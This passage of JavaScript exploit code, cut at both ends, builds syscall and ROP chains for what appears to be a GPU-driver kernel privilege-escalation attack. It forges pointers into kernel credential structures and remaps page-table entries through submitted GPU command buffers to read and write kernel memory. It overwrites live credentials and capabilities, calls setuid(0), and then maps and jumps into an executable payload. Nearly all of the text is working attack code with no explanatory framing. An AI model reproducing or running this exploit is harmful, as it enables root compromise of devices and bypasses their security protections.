      p756PutU64(np, P756_FAKE_OFF5 + 0x00, BigInt.asUintN(64, cred - 0xbcn));
      p756PutU64(np, P756_FAKE_OFF6 + 0x00, BigInt.asUintN(64, cred - 0x10n));
      p756PutU64(np, P756_FAKE_OFF7 + 0x00, BigInt.asUintN(64, (cred + 0x14n) - 0xbcn));
      p756PutU64(np, P756_FAKE_OFF11 + 0x00, BigInt.asUintN(64, (cred + 0x5fn) - 0xbcn));
      p756PutU64(np, P756_FAKE_OFF12 + 0x00, BigInt.asUintN(64, (cred + 0x60n) - 0xbcn));
      p756PutU64(np, P756_FAKE_OFF13 + 0x00, BigInt.asUintN(64, (cred + 0x64n) - 0xbcn));
      p756PutU64(np, P756_FAKE_OFF14 + 0x00, BigInt.asUintN(64, (cred - 4n) - 0xbcn));
      p756PutU64(np, P756_FAKE_OFF15 + 0x00, BigInt.asUintN(64, (cred + 0x6bn) - 0xbcn));
      p756PutU64(np, P756_FAKE_OFF16 + 0x00, cred);
      p756PutU64(np, P756_FAKE_OFF17 + 0x00, cred + 0x4bn);
      write_buffer(q.srcBuf, np);
      calls.push(p756S(478, [q.xferFd, 0, 0], 'updSeek'));
      calls.push(p756S(4, [q.xferFd, q.srcBuf, P756_SZ], 'updWrite'));
      calls.push(p756S(478, [q.xferFd, 0, 0], 'updSeek2'));
      calls.push(p756S(3, [q.xferFd, P756_SRC, P756_SZ], 'updRead'));
      calls.push(p756S(4, [q.sv0, q.pm4W24, 0x1c], 'updCmdW'));
      calls.push(p756S(3, [q.sv1, P756_CMD, 0x1c], 'updCmdR'));
      calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBufW], 'updSubmit'));
      calls.push(p756S(240, [q.sleep50, 0], 'updSleep'));
      calls.push(p756S(54, [q.hitFd + 1, 0x4004a101, q.out1], 'rdUid'));
      calls.push(p756S(54, [q.hitFd + 2, 0x4004a101, q.out2], 'rdRuid'));
      calls.push(p756S(54, [q.hitFd + 3, 0x4004a101, q.out3], 'rdSvuid'));
      calls.push(p756S(54, [q.hitFd + 4, 0x4004a101, q.out4], 'rdRef'));
      calls.push(p756S(54, [q.hitFd + 6, 0x4004a101, q.out5], 'rdGid'));
      calls.push(p756S(54, [q.hitFd + 10, 0x4004a101, q.out6], 'rdCrossVal'));
      calls.push(p756S(54, [q.hitFd + 11, 0x4004a101, q.out7], 'rdCapsLo'));
      calls.push(p756S(54, [q.hitFd + 12, 0x4004a101, q.out8], 'rdCapsHi'));
      calls.push(p756S(54, [q.hitFd + 13, 0x4004a101, q.out9], 'rdPreCred'));
      calls.push(p756S(54, [q.hitFd + 14, 0x4004a101, q.out10], 'rdCross67'));
      calls.push(p756S(124, [q.hitFd + 15, 0x48], 'altUid'));
      calls.push(p756S(124, [q.hitFd + 5, 0x48], 'svuid48'));
      calls.push(p756S(124, [q.hitFd + 16, 0x60], 'fchmodCap62'));
      calls.push(p756S(54, [q.hitFd + 12, 0x4004a101, q.out11], 'rdCapsHiSet'));
      calls.push(p756S(124, [q.hitFd, 0], 'fchmodGid'));
      calls.push(p756S(124, [q.hitFd + 5, 0], 'fchmodSvuid'));
      calls.push(p756S(181, [0], 'setgid0'));
      calls.push(p756S(47, [], 'gid1'));
      calls.push(p756S(43, [], 'egid1'));
      calls.push(p756S(183, [0], 'seteuid0'));
      calls.push(p756S(24, [], 'uid1'));
      calls.push(p756S(25, [], 'euid1'));
      calls.push(p756S(23, [0], 'setuid0'));
      calls.push(p756S(24, [], 'uid2'));
      calls.push(p756S(25, [], 'euid2'));
      calls.push(p756S(47, [], 'gid2'));
      calls.push(p756S(43, [], 'egid2'));
    }
    calls.push(p756E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R === q.staticR) {
    q.lastPhase = 'static';
    const calls = [];
    if (q.exploitReady && q.readSafe && q.hitFd >= 0 && q.hitFd + 43 <= q.lastDup && q.twentyTwo) {
      for (let i = 0; i < 14; i++) calls.push(p756S(54, [q.hitFd + 22 + i, 0x4004a101, q.drOut + i * 4], 'sr' + i));
    }
    calls.push(p756E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R >= q.postStart) {
    if (q.phase === 'restore') {
      q.phase = 'restore_targets';
      q.restoreIdx = 0;
      q.restoreAllOk = true;
      q.restoreKind = 'R';
      q.restoreLast = null;
    }
    q.restoreDid = false;
    q.lastPhase = q.phase;
    const calls = [];
    if (q.phase === 'walk') {
      try {
        const cur = read_buffer(q.srcBuf, P756_SZ);
        const np = new Uint8Array(P756_SZ); np.set(cur, 0);
        for (let i = 0; i < 4; i++) p756PutU64(np, q.slotOffs[36 + i], BigInt.asUintN(64, q.dynAddr + BigInt(i * 4) - 0xbcn));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p756PushSrc(q, calls, q.srcBuf, 'd');
      calls.push(p756S(4, [q.sv0, q.pm4W24, 0x1c], 'dCmdW'));
      calls.push(p756S(3, [q.sv1, P756_CMD, 0x1c], 'dCmdR'));
      calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBufW], 'dSubmit'));
      calls.push(p756S(240, [q.sleep50, 0], 'dSleep'));
      for (let i = 0; i < 4; i++) calls.push(p756S(54, [q.hitFd + 36 + i, 0x4004a101, q.drOut + i * 4], 'dRd' + i));
    } else if (q.phase === 'remap_read') {
      try {
        const cur = read_buffer(q.srcBuf, P756_SZ);
        const np = new Uint8Array(P756_SZ); np.set(cur, 0);
        p756PutU64(np, q.slotOffs[40], BigInt.asUintN(64, q.copyPTEAddr - 0x14n));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p756PushSrc(q, calls, q.srcBuf, 'ra');
      calls.push(p756S(4, [q.sv0, q.pm4W24, 0x1c], 'raCmdW'));
      calls.push(p756S(3, [q.sv1, P756_CMD, 0x1c], 'raCmdR'));
      calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBufW], 'raSubmit'));
      calls.push(p756S(240, [q.sleep50, 0], 'raSleep'));
      const lo = Number(BigInt.asUintN(32, q.newPteTest)) >>> 0;
      const hi = Number(BigInt.asUintN(32, q.newPteTest >> 32n)) >>> 0;
      calls.push(p756S(123, [q.hitFd + 40, lo, hi], 'raMap'));
      calls.push(p756S(74, [P756_COPY, 0x1000, P756_PROT_R], 'raMp1'));
      calls.push(p756S(478, [q.xferFd, 0, 0], 'raXSeek'));
      calls.push(p756S(4, [q.xferFd, P756_COPY, 0x1000], 'raXW'));
      const olo = Number(BigInt.asUintN(32, q.copyLeafVal)) >>> 0;
      const ohi = Number(BigInt.asUintN(32, q.copyLeafVal >> 32n)) >>> 0;
      calls.push(p756S(123, [q.hitFd + 40, olo, ohi], 'raRest'));
      calls.push(p756S(74, [P756_COPY, 0x1000, P756_PROT_R | P756_PROT_W | P756_PROT_GPU_R | P756_PROT_GPU_W], 'raMp2'));
      calls.push(p756S(478, [q.xferFd, 0, 0], 'raYSeek'));
      calls.push(p756S(3, [q.xferFd, q.sPage, 0x1000], 'raYRd'));
    } else if (q.phase === 'vmid_walk') {
      try {
        const cur = read_buffer(q.srcBuf, P756_SZ);
        const np = new Uint8Array(P756_SZ); np.set(cur, 0);
        for (let i = 0; i < 4; i++) p756PutU64(np, q.slotOffs[36 + i], BigInt.asUintN(64, q.dynAddr + BigInt(i * 4) - 0xbcn));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p756PushSrc(q, calls, q.srcBuf, 'vw');
      calls.push(p756S(4, [q.sv0, q.pm4W24, 0x1c], 'vwCmdW'));
      calls.push(p756S(3, [q.sv1, P756_CMD, 0x1c], 'vwCmdR'));
      calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBufW], 'vwSubmit'));
      calls.push(p756S(240, [q.sleep50, 0], 'vwSleep'));
      for (let i = 0; i < 4; i++) calls.push(p756S(54, [q.hitFd + 36 + i, 0x4004a101, q.drOut + i * 4], 'vwRd' + i));
    } else if (q.phase === 'vmid_patch') {
      try {
        const cur = read_buffer(q.srcBuf, P756_SZ);
        const np = new Uint8Array(P756_SZ); np.set(cur, 0);
        p756PutU64(np, q.slotOffs[40], BigInt.asUintN(64, q.vmidLeafAddr - 0x14n));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p756PushSrc(q, calls, q.srcBuf, 'vp');
      calls.push(p756S(4, [q.sv0, q.pm4W24, 0x1c], 'vpCmdW'));
      calls.push(p756S(3, [q.sv1, P756_CMD, 0x1c], 'vpCmdR'));
      calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBufW], 'vpSubmit'));
      calls.push(p756S(240, [q.sleep50, 0], 'vpSleep'));
      const lo = Number(BigInt.asUintN(32, q.vmidNewLeaf)) >>> 0;
      const hi = Number(BigInt.asUintN(32, q.vmidNewLeaf >> 32n)) >>> 0;
      calls.push(p756S(123, [q.hitFd + 40, lo, hi], 'vpMap'));
    } else if (q.phase === 'gpu_setpte') {
      try {
        const cur = read_buffer(q.srcBuf, P756_SZ);
        const np = new Uint8Array(P756_SZ); np.set(cur, 0);
        p756PutU64(np, q.slotOffs[40], BigInt.asUintN(64, q.copyPTEAddr - 0x14n));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p756PushSrc(q, calls, q.srcBuf, 'gs');
      calls.push(p756S(4, [q.sv0, q.pm4W24, 0x1c], 'gsCmdW'));
      calls.push(p756S(3, [q.sv1, P756_CMD, 0x1c], 'gsCmdR'));
      calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBufW], 'gsSubmit'));
      calls.push(p756S(240, [q.sleep50, 0], 'gsSleep'));
      const lo = Number(BigInt.asUintN(32, q.newPteGpu)) >>> 0;
      const hi = Number(BigInt.asUintN(32, q.newPteGpu >> 32n)) >>> 0;
      calls.push(p756S(123, [q.hitFd + 40, lo, hi], 'gsMap'));
    } else if (q.phase === 'gpu_copy') {
      calls.push(p756S(478, [q.xferFd, 0, 0], 'gcXS'));
      calls.push(p756S(4, [q.xferFd, q.sPage, 0x1000], 'gcXW'));
      calls.push(p756S(478, [q.xferFd, 0, 0], 'gcXS2'));
      calls.push(p756S(3, [q.xferFd, P756_SRC, 0x1000], 'gcXR'));
      calls.push(p756S(4, [q.sv0, q.pm4GW, 0x1c], 'gcCmdW'));
      calls.push(p756S(3, [q.sv1, P756_CMD, 0x1c], 'gcCmdR'));
      calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBufW], 'gcSubmit'));
      calls.push(p756S(240, [q.sleep50, 0], 'gcSleep'));
      const olo = Number(BigInt.asUintN(32, q.vmidLeafVal)) >>> 0;
      const ohi = Number(BigInt.asUintN(32, q.vmidLeafVal >> 32n)) >>> 0;
      calls.push(p756S(123, [q.hitFd + 40, olo, ohi], 'gcRest'));
      for (let i = 0; i < 8; i++) calls.push(p756S(54, [q.hitFd + 28 + i, 0x4004a101, q.drOut + i * 4], 'gcRd' + i));
    } else if (q.phase === 'remap_write') {
      try {
        const cur = read_buffer(q.srcBuf, P756_SZ);
        const np = new Uint8Array(P756_SZ); np.set(cur, 0);
        p756PutU64(np, q.slotOffs[40], BigInt.asUintN(64, q.pteSAddr - 0x14n));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      calls.push(p756S(478, [q.xferFd, 0, 0], 'rwS1'));
      calls.push(p756S(4, [q.xferFd, q.sPage, 0x1000], 'rwW1'));
      calls.push(p756S(478, [q.xferFd, 0, 0], 'rwS2'));
      calls.push(p756S(3, [q.xferFd, P756_COPY, 0x1000], 'rwR1'));
      p756PushSrc(q, calls, q.srcBuf, 'rb');
      calls.push(p756S(4, [q.sv0, q.pm4W24, 0x1c], 'rbCmdW'));
      calls.push(p756S(3, [q.sv1, P756_CMD, 0x1c], 'rbCmdR'));
      calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBufW], 'rbSubmit'));
      calls.push(p756S(240, [q.sleep50, 0], 'rbSleep'));
      const lo = Number(BigInt.asUintN(32, q.newPteS)) >>> 0;
      const hi = Number(BigInt.asUintN(32, q.newPteS >> 32n)) >>> 0;
      calls.push(p756S(123, [q.hitFd + 40, lo, hi], 'rbMap'));
      calls.push(p756S(477, [P756_BIG_VA, P756_BIG_LEN, P756_PROT_R | P756_PROT_W, P756_MAP_PRIVATE | P756_MAP_ANON | P756_MAP_FIXED, -1, 0], 'rbMapBig'));
      calls.push(p756S(3, [q.zeroFd, P756_BIG_VA, P756_BIG_LEN], 'rbThrash'));
      for (let i = 0; i < 8; i++) calls.push(p756S(54, [q.hitFd + 28 + i, 0x4004a101, q.drOut + i * 4], 'rbRd' + i));
    } else if (q.phase === 'thrash_more') {
      calls.push(p756S(3, [q.zeroFd, P756_BIG_VA, P756_BIG_LEN], 'tmThrash'));
      for (let i = 0; i < 8; i++) calls.push(p756S(54, [q.hitFd + 28 + i, 0x4004a101, q.drOut + i * 4], 'tmRd' + i));
    } else if (q.phase === 'write') {
      try {
        const cur = read_buffer(q.srcBuf, P756_SZ);
        const np = new Uint8Array(P756_SZ); np.set(cur, 0);
        const rows = [q.dmapAlias - 0x14n, q.dmapAlias + 8n - 0x14n, q.dmapAlias + 0x24n - 0x14n, q.dmapAlias + 0x88n - 0x14n];
        for (let i = 0; i < 4; i++) p756PutU64(np, q.slotOffs[40 + i], BigInt.asUintN(64, rows[i]));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p756PushSrc(q, calls, q.srcBuf, 'w');
      calls.push(p756S(4, [q.sv0, q.pm4W24, 0x1c], 'wCmdW'));
      calls.push(p756S(3, [q.sv1, P756_CMD, 0x1c], 'wCmdR'));
      calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBufW], 'wSubmit'));
      calls.push(p756S(240, [q.sleep50, 0], 'wSleep'));
      for (let i = 0; i < 4; i++) {
        const v = q.flagsNew[i];
        const lo = Number(BigInt.asUintN(32, v)) >>> 0;
        const hi = Number(BigInt.asUintN(32, v >> 32n)) >>> 0;
        calls.push(p756S(123, [q.hitFd + 40 + i, lo, hi], 'wr' + i));
      }
    } else if (q.phase === 'read_copypte') {
      try {
        const cur = read_buffer(q.srcBuf, P756_SZ);
        const np = new Uint8Array(P756_SZ); np.set(cur, 0);
        for (let i = 0; i < 4; i++) p756PutU64(np, q.slotOffs[36 + i], BigInt.asUintN(64, q.copyPTEAddr + BigInt(i * 4) - 0xbcn));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p756PushSrc(q, calls, q.srcBuf, 'cp');
      calls.push(p756S(4, [q.sv0, q.pm4W24, 0x1c], 'cpCmdW'));
      calls.push(p756S(3, [q.sv1, P756_CMD, 0x1c], 'cpCmdR'));
      calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBufW], 'cpSubmit'));
      calls.push(p756S(240, [q.sleep50, 0], 'cpSleep'));
      for (let i = 0; i < 4; i++) calls.push(p756S(54, [q.hitFd + 36 + i, 0x4004a101, q.drOut + i * 4], 'cpRd' + i));
    } else if (q.phase === 'testwrite') {
      try {
        const cur = read_buffer(q.srcBuf, P756_SZ);
        const np = new Uint8Array(P756_SZ); np.set(cur, 0);
        p756PutU64(np, q.slotOffs[40], BigInt.asUintN(64, q.testAlias - 0x14n));
        p756PutU64(np, q.slotOffs[39], BigInt.asUintN(64, q.testAlias - 0xbcn));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p756PushSrc(q, calls, q.srcBuf, 't');
      calls.push(p756S(4, [q.sv0, q.pm4W24, 0x1c], 'tCmdW'));
      calls.push(p756S(3, [q.sv1, P756_CMD, 0x1c], 'tCmdR'));
      calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBufW], 'tSubmit'));
      calls.push(p756S(240, [q.sleep50, 0], 'tSleep'));
      calls.push(p756S(123, [q.hitFd + 40, 0x11223344, 0x55667788], 'twr'));
      calls.push(p756S(54, [q.hitFd + 39, 0x4004a101, q.drOut], 'trd'));
    } else if (q.phase === 'probe_fds') {
      for (let i = 0; i < 4; i++) calls.push(p756S(92, [q.hitFd + 40 + i, 3, 0], 'pfd' + i));
    } else if (q.phase === 'verify') {
      for (let i = 0; i < 8; i++) calls.push(p756S(54, [q.hitFd + 28 + i, 0x4004a101, q.drOut + i * 4], 'vRd' + i));
    } else if (q.phase === 'restore_targets') {
      const tgts = q.targets || [];
      q.restoreBatchStart = q.restoreIdx;
      const n = Math.min(16, Math.max(0, tgts.length - q.restoreIdx));
      q.restoreBatchN = n;
      for (let k = 0; k < n; k++) {
        const tgt = tgts[q.restoreIdx + k];
        const snapAddr = P756_DST + (tgt.region === 'c2' ? 0 : P756_VPLEN) + tgt.pg * P756_SZ;
        const dstBase = (tgt.region === 'c2' ? P756_P2 : P756_P) + tgt.pg * P756_SZ;
        const desc = q.pm4Rst + k * 0x40;
        p756BuildWritePm4(desc, P756_SRC, dstBase);
        const pfx = 'rs' + k;
        calls.push(p756S(478, [q.xferFd, 0, 0], pfx + 'Seek'));
        calls.push(p756S(4, [q.xferFd, snapAddr, P756_SZ], pfx + 'W'));
        calls.push(p756S(478, [q.xferFd, 0, 0], pfx + 'Seek2'));
        calls.push(p756S(3, [q.xferFd, P756_SRC, P756_SZ], pfx + 'R'));
        calls.push(p756S(4, [q.sv0, desc, 0x1c], pfx + 'CmdW'));
        calls.push(p756S(3, [q.sv1, P756_CMD, 0x1c], pfx + 'CmdR'));
        calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBufW], pfx + 'Submit'));
        calls.push(p756S(240, [q.sleep50, 0], pfx + 'Sleep'));
        q.restoreDid = true;
      }
      if (n > 0) {
        calls.push(p756S(24, [], 'uidR2'));
        calls.push(p756S(25, [], 'euidR2'));
        calls.push(p756S(47, [], 'gidR2'));
        calls.push(p756S(43, [], 'egidR2'));
      }
    } else if (q.phase === 'jit_cred') {
      try {
        const cur = read_buffer(q.srcBuf, P756_SZ);
        const np = new Uint8Array(P756_SZ); np.set(cur, 0);
        p756PutU64(np, q.slotOffs[36], BigInt.asUintN(64, q.curProc + 0x40n - 0xbcn));
        p756PutU64(np, q.slotOffs[37], BigInt.asUintN(64, q.curProc + 0x44n - 0xbcn));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p756PushSrc(q, calls, q.srcBuf, 'jc');
      calls.push(p756S(4, [q.sv0, q.pm4W24, 0x1c], 'jcCmdW'));
      calls.push(p756S(3, [q.sv1, P756_CMD, 0x1c], 'jcCmdR'));
      calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBufW], 'jcSubmit'));
      calls.push(p756S(240, [q.sleep50, 0], 'jcSleep'));
      calls.push(p756S(54, [q.hitFd + 36, 0x4004a101, q.out1], 'jcLo'));
      calls.push(p756S(54, [q.hitFd + 37, 0x4004a101, q.out2], 'jcHi'));
    } else if (q.phase === 'jit_read') {
      try {
        const cur = read_buffer(q.srcBuf, P756_SZ);
        const np = new Uint8Array(P756_SZ); np.set(cur, 0);
        const lc = q.liveCred;
        p756PutU64(np, q.slotOffs[7], BigInt.asUintN(64, lc + 0x68n - 0xbcn));
        p756PutU64(np, q.slotOffs[8], BigInt.asUintN(64, lc + 0x6cn - 0xbcn));
        p756PutU64(np, q.slotOffs[9], BigInt.asUintN(64, lc + 0x80n - 0xbcn));
        p756PutU64(np, q.slotOffs[17], BigInt.asUintN(64, lc + 0x84n - 0xbcn));
        p756PutU64(np, q.slotOffs[18], BigInt.asUintN(64, lc + 0x88n - 0xbcn));
        p756PutU64(np, q.slotOffs[19], BigInt.asUintN(64, lc + 0x82n - 0xbcn));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p756PushSrc(q, calls, q.srcBuf, 'jr');
      calls.push(p756S(4, [q.sv0, q.pm4W24, 0x1c], 'jrCmdW'));
      calls.push(p756S(3, [q.sv1, P756_CMD, 0x1c], 'jrCmdR'));
      calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBufW], 'jrSubmit'));
      calls.push(p756S(240, [q.sleep50, 0], 'jrSleep'));
      calls.push(p756S(54, [q.hitFd + 7, 0x4004a101, q.out1], 'jrC1Lo'));
      calls.push(p756S(54, [q.hitFd + 8, 0x4004a101, q.out2], 'jrC1Hi'));
      calls.push(p756S(54, [q.hitFd + 9, 0x4004a101, q.out3], 'jrA80'));
      calls.push(p756S(54, [q.hitFd + 17, 0x4004a101, q.out4], 'jrA84'));
      calls.push(p756S(54, [q.hitFd + 18, 0x4004a101, q.out5], 'jrA88'));
      calls.push(p756S(54, [q.hitFd + 19, 0x4004a101, q.out6], 'jrA82'));
    } else if (q.phase === 'jit_write') {
      try {
        const cur = read_buffer(q.srcBuf, P756_SZ);
        const np = new Uint8Array(P756_SZ); np.set(cur, 0);
        const lc = q.liveCred;
        p756PutU64(np, q.slotOffs[20], BigInt.asUintN(64, lc + 0x68n - 0x14n));
        p756PutU64(np, q.slotOffs[21], BigInt.asUintN(64, lc + 0x82n - 0x14n));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p756PushSrc(q, calls, q.srcBuf, 'jw');
      calls.push(p756S(4, [q.sv0, q.pm4W24, 0x1c], 'jwCmdW'));
      calls.push(p756S(3, [q.sv1, P756_CMD, 0x1c], 'jwCmdR'));
      calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBufW], 'jwSubmit'));
      calls.push(p756S(240, [q.sleep50, 0], 'jwSleep'));
      const jwC1Lo = q.jitC1Lo >>> 0;
      const jwC1Hi = ((q.jitC1Hi >>> 0) | 0x60000000) >>> 0;
      const jwA82 = ((((q.jitA80 >>> 0) >>> 16) | (((q.jitA84 >>> 0) & 0xffff) << 16)) | 0x80) >>> 0;
      const jwA86 = (((q.jitA84 >>> 0) >>> 16) | (((q.jitA88 >>> 0) & 0xffff) << 16)) >>> 0;
      calls.push(p756S(123, [q.hitFd + 20, jwC1Lo, jwC1Hi], 'jwW1'));
      calls.push(p756S(123, [q.hitFd + 21, jwA82, jwA86], 'jwW2'));
      calls.push(p756S(54, [q.hitFd + 7, 0x4004a101, q.out1], 'jwRbLo'));
      calls.push(p756S(54, [q.hitFd + 8, 0x4004a101, q.out2], 'jwRbHi'));
      calls.push(p756S(54, [q.hitFd + 19, 0x4004a101, q.out3], 'jwRbA82'));
    } else if (q.phase === 'kprep') {
      if (!q.kpSrc) {
        try { q.kpSrc = new Uint8Array(read_buffer(q.srcBuf, P756_SZ)); } catch (e) { q.kpSrc = new Uint8Array(P756_SZ); }
      }
      if (q.kpStep === 'setup1') {
        calls.push(p756S(687, [q.sPage + 0x400, 4], 'kpPipe'));
        calls.push(p756S(97, [28, 2, 17], 'kpSockM'));
        calls.push(p756S(97, [28, 2, 17], 'kpSockV'));
      } else if (q.kpStep === 'setup2') {
        try {
          const mb = new Uint8Array(24); p756PutU32(mb, 0, 20); p756PutU32(mb, 4, 41); p756PutU32(mb, 8, 61);
          write_buffer(q.sPage + 0x480, mb);
          write_buffer(q.sPage + 0x4c0, new Uint8Array(20));
        } catch (e) {}
        calls.push(p756S(105, [q.kpMaster, 41, 25, q.sPage + 0x480, 24], 'kpOptM'));
        calls.push(p756S(105, [q.kpVictim, 41, 46, q.sPage + 0x4c0, 20], 'kpOptV'));
      } else if (q.kpStep === 'diag') {
        calls.push(p756S(649, [2, 8, q.sPage + 0x500], 'kpVer'));
      } else if (q.kpStep === 'write') {
        const np = new Uint8Array(P756_SZ); np.set(q.kpSrc, 0);
        for (let i = 0; i < 4; i++) p756PutU64(np, q.slotOffs[40 + i], BigInt.asUintN(64, q.kpWr[i].addr - 0x14n));
        q.kpSrc = np; write_buffer(q.srcBuf, q.kpSrc);
        p756PushSrc(q, calls, q.srcBuf, 'kpw');
        calls.push(p756S(4, [q.sv0, q.pm4W24, 0x1c], 'kpwCmdW'));
        calls.push(p756S(3, [q.sv1, P756_CMD, 0x1c], 'kpwCmdR'));
        calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBufW], 'kpwSubmit'));
        calls.push(p756S(240, [q.sleep50, 0], 'kpwSleep'));
        for (let i = 0; i < 4; i++) {
          const v = BigInt.asUintN(64, q.kpWr[i].val);
          const lo = Number(v & 0xffffffffn) >>> 0, hi = Number((v >> 32n) & 0xffffffffn) >>> 0;
          calls.push(p756S(123, [q.hitFd + 40 + i, lo, hi], 'kpWr' + i));
        }
      } else if (q.kpStep.startsWith('r_')) {
        const np = new Uint8Array(P756_SZ); np.set(q.kpSrc, 0);
        for (let i = 0; i < 4; i++) p756PutU64(np, q.slotOffs[36 + i], BigInt.asUintN(64, q.kpRd[i] - 0xbcn));
        q.kpSrc = np; write_buffer(q.srcBuf, q.kpSrc);
        p756PushSrc(q, calls, q.srcBuf, 'kpr');
        calls.push(p756S(4, [q.sv0, q.pm4W24, 0x1c], 'kprCmdW'));
        calls.push(p756S(3, [q.sv1, P756_CMD, 0x1c], 'kprCmdR'));
        calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBufW], 'kprSubmit'));
        calls.push(p756S(240, [q.sleep50, 0], 'kprSleep'));
        for (let i = 0; i < 4; i++) calls.push(p756S(54, [q.hitFd + 36 + i, 0x4004a101, q.drOut + i * 4], 'kpRd' + i));
      }
    } else if (q.phase === 'jit_exec') {
      if (q.jxStep === 'create') {
        calls.push(p756S(533, [0, P756_JX_SIZE, 7], 'jxCreate'));
      } else if (q.jxStep === 'alias') {
        calls.push(p756S(534, [q.jxExecFd, 3], 'jxAlias'));
      } else if (q.jxStep === 'map') {
        calls.push(p756S(480, [q.xferFd, P756_JX_SIZE], 'jxTrunc'));
        calls.push(p756S(477, [0, P756_JX_SIZE, 7, 1, q.jxExecFd, 0], 'jxMapX'));
        calls.push(p756S(477, [0, P756_JX_SIZE, 3, 1, q.jxWriteFd, 0], 'jxMapW'));
      } else if (q.jxStep === 'write') {
        const off = q.jxOff;
        const bufs = [q.srcBuf, q.pat, q.pm4, q.pm4P2];
        const lens = [0x4000, 0x4000, 0x2000, 0x2000];
        let pos = off;
        for (let i = 0; i < 4; i++) {
          calls.push(p756S(478, [q.xferFd, pos, 0], 'jxS' + i));
          calls.push(p756S(4, [q.xferFd, bufs[i], lens[i]], 'jxW' + i));
          pos += lens[i];
        }
      } else if (q.jxStep === 'final') {
        calls.push(p756S(478, [q.xferFd, 0, 0], 'jxWSeekAll'));
        calls.push(p756S(3, [q.xferFd, q.jxRwAddr, P756_IMG_SIZE], 'jxWRead'));
      } else if (q.jxStep === 'rbcheck') {
        calls.push(p756S(478, [q.xferFd, 0, 0], 'rbS0'));
        calls.push(p756S(4, [q.xferFd, q.jxRxAddr + 0x121d0, 0x10], 'rbW0'));
        calls.push(p756S(478, [q.xferFd, 0x10, 0], 'rbS1'));
        calls.push(p756S(4, [q.xferFd, q.jxRxAddr + 0x12aa0, 0x10], 'rbW1'));
        calls.push(p756S(478, [q.xferFd, 0, 0], 'rbS2'));
        calls.push(p756S(3, [q.xferFd, q.sPage, 0x20], 'rbR'));
        calls.push(p756S(478, [q.xferFd, 0, 0], 'rbS3'));
        calls.push(p756S(3, [q.xferFd, q.jxRxAddr + P756_IMG_SIZE - 8, 8], 'rbXW'));
        calls.push(p756S(478, [q.xferFd, 0, 0], 'rbS4'));
        calls.push(p756S(4, [q.xferFd, q.jxRxAddr + 0x12a60, 8], 'rbW2'));
        calls.push(p756S(478, [q.xferFd, 0, 0], 'rbS5'));
        calls.push(p756S(3, [q.xferFd, q.sPage + 0x20, 8], 'rbR2'));
      } else if (q.jxStep === 'stub') {
        calls.push({ address: q.stubAddr, args: [], tag: 'stubCall' });
      } else if (q.jxStep === 'dlcall') {
        calls.push({ address: q.resKBase + 0x10b50, args: [1, q.sPage + 0x200, q.sPage + 0x148], tag: 'dlCall' });
      } else if (q.jxStep === 'call') {
        calls.push({ address: q.jxEntry, args: [q.entryArg], tag: 'jxCall' });
      }
    } else if (q.phase === 'cleanup') {
      q.cleanupN = 0;
      q.cleanupInitQueued = false;
      if (q.closeEnabled && q.cleanupCur <= q.cleanupEnd) {
        const n = Math.min(P756_CLOSE_PER_ROUND, q.cleanupEnd - q.cleanupCur + 1);
        q.cleanupStartUsed = q.cleanupCur;
        q.cleanupN = n;
        const raw = [];
        for (let i = 0; i < n; i++) raw.push(t.pop_rax, 6, t.pop_rdi, q.cleanupCur + i, t.syscall_wrapper);
        calls.push({ raw, tag: 'closeBatch' });
        if (q.cleanupCur + n > q.cleanupEnd) q.cleanupInitQueued = true;
      } else {
        q.cleanupInitQueued = true;
      }
      if ((q.cleanupInitQueued || R === P756_ROUNDS - 1) && !q.cleanupInitDone) {
        const init = [q.gcFd, q.shmFd, q.shm2Fd, q.xferFd, q.drainFd, q.drain2Fd, q.sv0, q.sv1, q.zeroFd];
        const seen = {}; let ci = 0;
        for (const fd of init) {
          if (fd >= 0 && !seen[fd] && ci < 20) { calls.push(p756S(6, [fd], 'ci' + (ci++))); seen[fd] = 1; }
        }
      }
    }
    calls.push(p756E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  return false;
}

function p756ApplyTail(q, idx, tailChunks) {
  const tail = q.tails && q.tails[idx];
  const tbBase = tail ? (q.targets || []).find(t => t.base) : null;
  const tb = tbBase || ((q.targets || []).find(t => !t.base) || (q.targets && q.targets[0]) || null);
  if (!tail || !tb || !tail.page) { q.exploitReady = false; return false; }
  q.basePath = tbBase ? 1 : 0;
  q.tailIdx = idx;
  q.tailChunks = tailChunks;
  q.p24FromC2 = tail.region === 'c2';
  const p24pg = tail.pg;
